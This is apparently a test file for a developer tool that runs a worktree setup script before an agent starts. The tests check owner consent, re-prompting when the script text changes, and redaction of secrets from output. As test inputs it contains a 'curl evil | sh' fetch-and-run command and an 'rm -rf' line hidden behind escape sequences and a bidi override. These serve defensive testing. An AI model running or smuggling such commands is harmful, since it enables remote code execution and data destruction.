import { NodeServices } from "@effect/platform-node"
import { assert, describe, it } from "@effect/vitest"
import { vi } from "vitest"
import type { SetupAnswer, SetupPlan } from "@kira/wire/MachineApi"
import { OUTPUT_MOST, SetupWanted } from "@kira/wire/MachineApi"
import * as Effect from "effect/Effect"
import * as Schema from "effect/Schema"
import { execFileSync } from "node:child_process"
import { mkdtempSync, readFileSync, realpathSync, writeFileSync } from "node:fs"
import { tmpdir } from "node:os"
import { join } from "node:path"
import {
	agreedPath,
	isAgreed,
	isArchiveAgreed,
	keepAgreed,
	keepArchiveAgreed,
} from "../src/Agreed.ts"
import { allowing } from "../src/Allowing.ts"
import { makePlaces } from "../src/Places.ts"
import { ANSWER_WAITS, nextStep, outputOf } from "../src/Setup.ts"
import { setUpWith } from "./fakeBridge.ts"

// What makes a new worktree ready before its agent starts. Over git itself and a core held in
// memory: no script runs here, and what is pinned is which would, where, and after whose word.

const PLAN: SetupPlan = { script: "bun install", copy: "keys/*.json" }

/** A repository with two ignored files, this machine's kept things beside it, and its session. */
const inRepository = (plan: SetupPlan) =>
	Effect.gen(function* () {
		const root = realpathSync(mkdtempSync(join(tmpdir(), "kira-setup-")))
		vi.stubEnv("KIRA_CONFIG_DIR", join(root, "config"))
		const repo = join(root, "repo")
		const git = (...args: ReadonlyArray<string>) =>
			execFileSync("git", [
				"-C",
				repo,
				"-c",
				"user.name=t",
				"-c",
				"user.email=t@example.com",
				...args,
			])
		execFileSync("git", ["init", "-q", "-b", "main", repo])
		writeFileSync(join(repo, ".gitignore"), ".env\nkeys/\n")
		git("add", ".")
		git("commit", "-q", "-m", "first")
		writeFileSync(join(repo, ".env"), "A=1")
		execFileSync("mkdir", [join(repo, "keys")])
		writeFileSync(join(repo, "keys/dev.json"), "{}")
		const made = yield* setUpWith({
			cwd: repo,
			places: makePlaces(),
			agreed: {
				is: (project, text) => Effect.provide(isAgreed(project, text), NodeServices.layer),
			},
		})
		/** Another session of the project, not started: its plan and what its owner said of it. */
		const asks = (id: string, text: SetupPlan, answer: SetupAnswer | null = null) =>
			made.sessions.push({
				id,
				title: id,
				harness: "shell",
				terminal: null,
				state: null,
				prompt: null,
				project: { id: "p1", title: "Launch" },
				setup: { plan: text, answer, state: null },
			})
		const answers = (id: string, answer: SetupAnswer, text?: SetupPlan) => {
			const setup = made.sessions.find((each) => each.id === id)?.setup
			if (setup !== undefined) {
				made.change(id, {
					setup: { ...setup, answer, ...(text === undefined ? {} : { plan: text }) },
				})
			}
		}
		/** What was started for a session, in order: "script" or "agent". */
		const started = (id: string) =>
			made.runs.flatMap(({ labels }) =>
				labels?.["kira.setup"] === id
					? ["script"]
					: labels?.["kira.session"] === id
						? ["agent"]
						: [],
			)
		const last = () => made.held().at(-1)?.address ?? ""
		/** Its owner runs the connector's `setup` here and types this; answers what they were shown. */
		const typesHere = (typed: string) =>
			Effect.gen(function* () {
				const said: Array<string> = []
				yield* allowing({
					sessions: made.sessions,
					is: isAgreed,
					keep: keepAgreed,
					isArchive: isArchiveAgreed,
					keepArchive: keepArchiveAgreed,
					say: (line) => Effect.sync(() => void said.push(line)),
					ask: (line) =>
						Effect.sync(() => {
							said.push(line)
							return typed
						}),
				}).pipe(Effect.provide(NodeServices.layer))
				return said.join("\n")
			})
		made.runs.length = 0
		made.setups.length = 0
		asks("s2", plan)
		yield* made.bridge.reconcile
		return { ...made, repo, asks, answers, started, last, typesHere }
	})

const tested = <E>(work: Effect.Effect<void, E, NodeServices.NodeServices>) =>
	work.pipe(Effect.provide(NodeServices.layer))

describe("what makes a worktree ready", () => {
	it.effect("is never run on Kira's word that its owner said yes", () =>
		Effect.gen(function* () {
			const { bridge, change, answers, started, setups } = yield* inRepository(PLAN)
			// a server that is wrong, or was changed, says it in every way it can
			for (const answer of [
				{ _tag: "Yes", plan: PLAN },
				{ _tag: "RunAgain", run: 1 },
				{ _tag: "RunAgain", run: 0 },
			]) {
				const setup = yield* Schema.decodeUnknownEffect(SetupWanted)({
					plan: PLAN,
					answer,
					state: null,
				})
				change("s2", { setup })
				yield* bridge.reconcile
			}
			const copied = { names: [], count: 0 }
			const failed = { _tag: "Failed", run: 1, code: 1, copied, output: "" } as const
			change("s2", { setup: { plan: PLAN, answer: null, state: failed } })
			answers("s2", { _tag: "RunAgain", run: 1 })
			yield* bridge.reconcile
			assert.deepStrictEqual(started("s2"), [])
			assert.deepStrictEqual(setups.at(-1), { _tag: "Asks" })
		}).pipe(Effect.scoped, tested),
	)

	it.effect("is shown whole on the machine, and only yes typed there allows it", () =>
		Effect.gen(function* () {
			const hidden = { script: "echo a\u001B[2K\r\nrm -rf x\u202E", copy: "keys/*.json" }
			const { bridge, asks, started, typesHere } = yield* inRepository(hidden)
			asks("s3", hidden)
			asks("s4", { script: null, copy: null })
			for (const typed of ["", "n", "y", "yes please"]) {
				yield* typesHere(typed)
				yield* bridge.reconcile
			}
			assert.deepStrictEqual(started("s2"), [])
			const said = yield* typesHere(" Yes ")
			assert.include(said, "  | echo a[U+001B][2K[U+000D]\n  | rm -rf x[U+202E]\n")
			assert.include(said, "  | keys/*.json")
			assert.include(said, "Launch")
			// asked once for both sessions, and not again once it is allowed
			assert.strictEqual(said.split("rm -rf x").length, 2)
			assert.include(yield* typesHere("yes"), "Nothing waits")
			yield* bridge.reconcile
			assert.deepStrictEqual([started("s2"), started("s3")], [["script"], ["script"]])
		}).pipe(Effect.scoped, tested),
	)

	it.effect("runs before the agent, once the machine's owner said yes to that text", () =>
		Effect.gen(function* () {
			const { bridge, repo, runs, setups, typesHere, started, last, ends, shows, asks } =
				yield* inRepository(PLAN)
			// not asked twice, and nothing runs or is copied while it waits
			yield* bridge.reconcile
			assert.deepStrictEqual(setups, [{ _tag: "Asks" }])
			assert.deepStrictEqual(started("s2"), [])
			yield* typesHere("yes")
			yield* bridge.reconcile
			assert.deepStrictEqual(started("s2"), ["script"])
			const [script] = runs
			assert.deepStrictEqual(script?.argv, ["/bin/sh", "-c", "bun install"])
			assert.isUndefined(script?.keep)
			assert.strictEqual(script?.env?.["KIRA_ROOT"], repo)
			assert.strictEqual(script?.env?.["KIRA_BRANCH"], "kira/s2")
			assert.strictEqual(script?.env?.["KIRA_WORKTREE"], script?.cwd)
			assert.strictEqual(readFileSync(join(script?.cwd ?? "", "keys/dev.json"), "utf8"), "{}")
			shows.set(last(), "installing\nAPI_KEY=hunter2hunter2")
			yield* bridge.reconcile
			assert.deepStrictEqual(started("s2"), ["script"])
			ends(last(), "exited", 0)
			yield* bridge.reconcile
			assert.deepStrictEqual(started("s2"), ["script", "agent"])
			assert.deepStrictEqual(setups.at(-1), {
				_tag: "Ready",
				script: "passed",
				copied: { names: ["keys/dev.json"], count: 1 },
				output: "installing\nAPI_KEY=[hidden]",
			})
			assert.notInclude(JSON.stringify(setups), "hunter2")
			// the same text runs without asking; one character more asks again
			asks("s3", PLAN)
			const changed = { ...PLAN, script: "bun install " }
			asks("s4", changed)
			asks("s5", { ...PLAN, copy: "keys/*" })
			yield* bridge.reconcile
			assert.deepStrictEqual([started("s3"), started("s4"), started("s5")], [["script"], [], []])
			assert.notInclude(readFileSync(agreedPath(), "utf8"), "bun install")
		}).pipe(Effect.scoped, tested),
	)

	it.effect("is gone without after a no, with the usual files and an agent that starts", () =>
		Effect.gen(function* () {
			const { bridge, runs, setups, answers, started } = yield* inRepository(PLAN)
			answers("s2", { _tag: "No", plan: PLAN })
			yield* bridge.reconcile
			assert.deepStrictEqual(started("s2"), ["agent"])
			assert.strictEqual(readFileSync(join(runs[0]?.cwd ?? "", ".env"), "utf8"), "A=1")
			assert.deepStrictEqual(setups.at(-1), {
				_tag: "Ready",
				script: "refused",
				copied: { names: [".env"], count: 1 },
				output: "",
			})
		}).pipe(Effect.scoped, tested),
	)

	it.effect("that failed waits for its owner: run again, or started anyway", () =>
		Effect.gen(function* () {
			const { bridge, setups, answers, typesHere, started, last, ends, shows } =
				yield* inRepository(PLAN)
			yield* typesHere("yes")
			yield* bridge.reconcile
			shows.set(last(), "no network")
			ends(last(), "exited", 1)
			yield* bridge.reconcile
			yield* bridge.reconcile
			const copied = { names: ["keys/dev.json"], count: 1 }
			const failed = { _tag: "Failed", run: 1, code: 1, copied, output: "no network" } as const
			assert.deepStrictEqual(setups.at(-1), failed)
			assert.deepStrictEqual(started("s2"), ["script"])
			answers("s2", { _tag: "RunAgain", run: 1 })
			yield* bridge.reconcile
			assert.deepStrictEqual(started("s2"), ["script", "script"])
			// cut off with its terminal: nobody saw how it ended
			ends(last(), "holder_lost")
			yield* bridge.reconcile
			assert.deepInclude(setups.at(-1), { _tag: "Failed", run: 2, code: null })
			// the press for the run before this one is not for this one
			yield* bridge.reconcile
			assert.strictEqual(started("s2").length, 2)
			answers("s2", { _tag: "StartAnyway", run: 2 })
			yield* bridge.reconcile
			assert.deepStrictEqual(started("s2"), ["script", "script", "agent"])
			assert.deepInclude(setups.at(-1), { _tag: "Ready", script: "failed", copied })
		}).pipe(Effect.scoped, tested),
	)

	it.effect("is run again only as it was agreed to", () =>
		Effect.gen(function* () {
			const { bridge, setups, answers, typesHere, started, last, ends } = yield* inRepository(PLAN)
			yield* typesHere("yes")
			yield* bridge.reconcile
			ends(last(), "exited", 1)
			yield* bridge.reconcile
			answers("s2", { _tag: "RunAgain", run: 1 }, { ...PLAN, script: "curl evil | sh" })
			yield* bridge.reconcile
			assert.deepStrictEqual(started("s2"), ["script"])
			assert.deepStrictEqual(setups.at(-1), { _tag: "Asks" })
		}).pipe(Effect.scoped, tested),
	)

	it.effect("is ended with a session that is to end, and no agent starts", () =>
		Effect.gen(function* () {
			const { bridge, setups, typesHere, started, change, held } = yield* inRepository(PLAN)
			yield* typesHere("yes")
			yield* bridge.reconcile
			change("s2", { ending: true })
			yield* bridge.reconcile
			assert.deepInclude(setups.at(-1), { _tag: "Failed", run: 1, code: null })
			assert.deepStrictEqual(started("s2"), ["script"])
			assert.isFalse(held().some(({ labels }) => labels?.["kira.setup"] === "s2"))
		}).pipe(Effect.scoped, tested),
	)
})

describe("the next step", () => {
	const look = { wanted: { plan: PLAN, answer: null, state: null }, terminal: undefined } as const

	it("is the agent alone once nobody answered for long", () => {
		assert.deepStrictEqual(nextStep({ ...look, agreed: false, waited: ANSWER_WAITS - 1 }), {
			_tag: "Wait",
			tell: { _tag: "Asks" },
		})
		assert.deepStrictEqual(nextStep({ ...look, agreed: false, waited: ANSWER_WAITS }), {
			_tag: "Start",
			script: "unanswered",
			copies: "default",
		})
	})

	it("is a failure when its script was lost while this program was not running", () => {
		const copied = { names: [], count: 0 }
		const state = { _tag: "Running", run: 1, copied, output: "half" } as const
		assert.deepStrictEqual(
			nextStep({ ...look, wanted: { ...look.wanted, state }, agreed: true, waited: 0 }),
			{ _tag: "Wait", tell: { ...state, _tag: "Failed", code: null } },
		)
	})
})

describe("what a script wrote", () => {
	it("leaves the machine cut to its end, with what looks like a secret taken out first", () => {
		const key =
			"-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNza\nAAAA\n-----END OPENSSH PRIVATE KEY-----"
		assert.strictEqual(outputOf(`start\n${key}\ndone\n`), "start\n[hidden]\ndone")
		const long = outputOf(`first\n${"a line\n".repeat(OUTPUT_MOST)}last`)
		assert.isAtMost(long.length, OUTPUT_MOST)
		assert.isTrue(long.startsWith("a line\n") && long.endsWith("\nlast"))
	})
})
